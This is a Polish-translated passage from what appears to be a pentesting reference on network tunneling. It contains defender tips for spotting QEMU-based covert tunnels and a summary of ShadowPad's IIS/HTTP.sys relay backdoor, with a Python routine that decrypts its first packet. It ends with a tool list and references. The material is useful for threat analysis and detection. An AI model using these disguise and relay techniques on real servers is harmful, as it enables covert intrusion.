### <span class="translation-source-anchor" id="defender-tips"></span>Wskazówki dla obrońców

• Generuj alerty dotyczące **nieoczekiwanych plików binarnych QEMU/VirtualBox/KVM** w ścieżkach zapisywalnych przez użytkowników.  
• Blokuj połączenia wychodzące inicjowane przez `qemu-system*.exe`.  
• Wyszukuj rzadko używane porty nasłuchujące (2222, 10022, …), które zaczynają nasłuchiwać zaraz po uruchomieniu QEMU.

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>Węzły przekazujące IIS/HTTP.sys za pomocą `HttpAddUrl` (ShadowPad)

Check Point opisuje moduł IIS ShadowPada jako narzędzie zmieniające przejęte brzegowe serwery WWW w węzły backdoorów i przekazujące ruch, przez przypisywanie prefiksów URL za pomocą `HttpAddUrl`.<sup>[[3]](#references)</sup>

Ten sam raport szczegółowo opisuje wartości domyślne, nasłuchiwacze z symbolami wieloznacznymi, deszyfrowanie pakietów, kolejki przekazywania ruchu oraz telemetrię debugowania, podsumowane poniżej.<sup>[[3]](#references)</sup>

* **Domyślne ustawienia konfiguracji** – jeśli konfiguracja JSON modułu nie zawiera wartości, moduł stosuje wiarygodne ustawienia domyślne IIS (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). Dzięki temu IIS odpowiada na nieszkodliwy ruch, używając właściwej identyfikacji wizualnej.
* **Przechwytywanie przez symbole wieloznaczne** – operatorzy podają rozdzieloną średnikami listę prefiksów URL (symbole wieloznaczne w hoście i ścieżce). Moduł wywołuje `HttpAddUrl` dla każdego wpisu, dzięki czemu HTTP.sys kieruje pasujące żądania do złośliwego modułu obsługi; pozostałe żądania są obsługiwane standardowo przez IIS.
* **Szyfrowanie pierwszego pakietu** – dwa pierwsze bajty treści żądania zawierają ziarno dla niestandardowego generatora liczb pseudolosowych PRNG o szerokości 32 bitów. Każdy kolejny bajt jest poddawany operacji XOR z wygenerowanym strumieniem klucza przed analizą protokołu:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Orkiestracja przekaźników** – moduł utrzymuje dwie listy: „serwery” (węzły nadrzędne) i „klienci” (implanty podrzędne). Wpisy są usuwane, jeśli przez około 30 sekund nie nadejdzie sygnał heartbeat. Gdy obie listy nie są puste, moduł łączy pierwszy działający serwer z pierwszym działającym klientem i po prostu przekazuje bajty między ich gniazdami, aż jedna ze stron zamknie połączenie.
* **Telemetria debugowania** – opcjonalne logowanie zapisuje źródłowy adres IP, docelowy adres IP i łączną liczbę przekazanych bajtów dla każdej pary. Badacze wykorzystali te ślady, aby odtworzyć sieć ShadowPad obejmującą wielu zaatakowanych.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>Inne narzędzia do sprawdzenia

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Ukrywanie się w cieniu: ukryte tunele za pośrednictwem wirtualizacji QEMU](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – Przed ToolShell: analiza wcześniejszych operacji ransomware grupy Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Wewnątrz Ink Dragon: ujawnienie sieci przekaźników i mechanizmów działania tajnej operacji ofensywnej](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Plik README Evil-WinRM](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Przewodnik referencyjny Nmap: omijanie ograniczeń zapory sieciowej/IDS](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [Podręcznik OpenBSD ssh](https://man.openbsd.org/ssh)
- [7] [Podręcznik OpenBSD sshd_config](https://man.openbsd.org/sshd_config)
- [8] [Informacje o wydaniu OpenSSH 9.6](https://www.openssh.org/txt/release-9.6)
- [9] [Plik README sshuttle](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: pivotowanie w Metasploit](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Dokumentacja modułu socks_proxy w Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Dokumentacja modułu autoroute w Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: proxy SOCKS](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: odwrotne przekierowanie portów](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [Plik README reGeorg](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Plik README Chisel](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Ligolo-ng: szybki start](https://docs.ligolo.ng/Quickstart/)
- [18] [Ligolo-ng: nasłuchujące porty](https://docs.ligolo.ng/Listeners/)
- [19] [Ligolo-ng: localhost](https://docs.ligolo.ng/Localhost/)
- [20] [README rpivot](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [podręcznik socat](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [podręcznik PuTTY Plink](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [opcje wiersza poleceń PuTTY](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [polecenie Microsoft netsh interface portproxy](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [README SocksOverRDP](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [dokumentacja Proxifier](https://www.proxifier.com/docs/win-v4/)
- [27] [reguły Proxification Rules w Proxifierze](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [podręcznik OpenVPN 2.7](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [README YARP](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [README iodine](https://code.kryo.se/iodine/README.html)
- [32] [README dnscat2](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [README dnscat2-powershell](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [README proxychains-ng](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: Nazwy domen — implementacja i specyfikacja](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [README ptunnel-ng](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [interfejs CLI agenta ngrok](https://ngrok.com/docs/agent/cli)
- [40] [interfejs inspekcji sieciowej ngrok](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [wirtualne hosty ngrok](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [konfiguracja agenta ngrok w wersji 2](https://ngrok.com/docs/agent/config/v2)
- [43] [omówienie Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/)
- [44] [Parametry źródła Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Konfiguracja Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Plik konfiguracyjny Cloudflare Tunnel](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Parametry uruchomieniowe Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [Koncepcje frp](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [Brama tunelowania SSH frp](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [Dokumentacja sieci QEMU](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [Plik README wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [Repozytorium źródłowe NetSPI BOFScale](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: tailnet z CDN utworzony za pomocą BOF-PE](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn — polecenia interfejsu CLI Dev Tunnels](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket — atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [APT NightEagle: GhostContainer i tunelowanie](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs — backdoor ClingSTUN w systemie Linux nadużywa publicznej infrastruktury STUN](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 — narzędzia do traversowania NAT (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 — wymagania dotyczące zachowania NAT dla jednokierunkowego UDP](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [Plik README Tailcat](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes — złośliwe oprogramowanie Kothamine używa tailcat od Tailscale, aby unikać wykrywania w sieci](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [Plik README Yggstack](https://github.com/yggdrasil-network/yggstack)
- [65] [Konfiguracja Yggdrasil: łączenie się z peerami](https://yggdrasil-network.github.io/configuration.html)
- [66] [FAQ Yggdrasil: anonimowość i peering](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: backdoor MythicRatatoskr z obsługą Yggdrasil](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research — Nie wszystko złoto, co się świeci](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
